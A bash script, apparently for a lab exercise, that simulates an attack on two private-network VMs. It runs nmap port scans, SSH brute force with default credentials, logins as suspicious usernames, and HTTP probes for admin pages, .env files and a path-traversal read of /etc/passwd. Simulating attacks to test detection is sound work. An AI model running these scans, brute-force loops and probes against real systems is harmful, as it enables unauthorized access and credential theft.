#!/bin/bash
TARGET_VM1="192.168.10.10"
TARGET_VM2="192.168.20.10"

echo "[*] Starting attack simulation..."

# Phase 1 — Port scans
echo "[*] Phase 1: Port scanning..."
nmap -sS -p 22,80,443,5000,5432 $TARGET_VM1 2>/dev/null
nmap -sS -p 22,80,443,5432 $TARGET_VM2 2>/dev/null

# Phase 2 — SSH brute force
echo "[*] Phase 2: SSH brute force..."
for user in root admin administrator test guest oracle; do
    for pass in password 123456 admin root letmein; do
        sshpass -p "$pass" ssh \
            -o StrictHostKeyChecking=no \
            -o ConnectTimeout=2 \
            $user@$TARGET_VM2 2>/dev/null || true
        sleep 0.5
    done
done

# Phase 3 — Invalid user attempts
echo "[*] Phase 3: Invalid users..."
for user in hacker attacker kali pentester exploit; do
    ssh -o StrictHostKeyChecking=no \
        -o ConnectTimeout=2 \
        $user@$TARGET_VM2 2>/dev/null || true
    sleep 1
done

# Phase 4 — HTTP probing
echo "[*] Phase 4: HTTP probing..."
for path in /admin /wp-admin /phpmyadmin /.env /config \
            /backup /api/v1/users /secret /../../../etc/passwd; do
    curl -s -o /dev/null --max-time 2 "http://$TARGET_VM1$path" || true
done

echo "[*] Attack simulation complete."
